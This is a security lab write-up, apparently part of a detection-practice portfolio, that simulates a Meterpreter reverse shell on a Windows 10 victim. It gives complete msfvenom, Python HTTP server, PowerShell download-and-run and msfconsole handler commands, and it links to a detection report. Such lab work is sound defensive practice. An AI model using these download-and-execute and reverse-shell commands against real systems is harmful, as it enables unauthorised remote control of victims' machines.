# ⚔️ Attack Simulation 03: Reverse Shell Execution (Metasploit / Meterpreter)

**MITRE ATT&CK:** T1105 Ingress Tool Transfer, T1071 Application Layer Protocol (C2), T1059 Command and Scripting Interpreter

**Step 1 — Generate payload (Kali):**
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.56.30 LPORT=4444 -f exe -o meterpreter.exe
```

**Step 2 — Serve the payload (Kali):**
```bash
python3 -m http.server 8080
```

![Payload hosted](../docs/04-msfvenom-server.png)

**Step 3 — Download on the victim (Windows PowerShell):**
```powershell
Invoke-WebRequest -Uri http://192.168.56.30:8080/meterpreter.exe -OutFile C:\Users\Public\meterpreter.exe
C:\Users\Public\meterpreter.exe
```

![File downloaded and executed](../docs/04-invoke-webrequest.png)

**Step 4 — Catch the session (Kali):**
```bash
msfconsole
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.56.30
set LPORT 4444
run
```

**Result:** Meterpreter session established at 01:29:55 (UTC+8), `192.168.56.30:4444 → 192.168.56.20:50109`. `sysinfo` confirmed the target (Windows 10, build 19045, WORKGROUP). The session died shortly after.

![Meterpreter session](../docs/04-meterpreter-session.png)

**Detection:** see [Incident Report 03](../incident-reports/03-reverse-shell-execution.md).
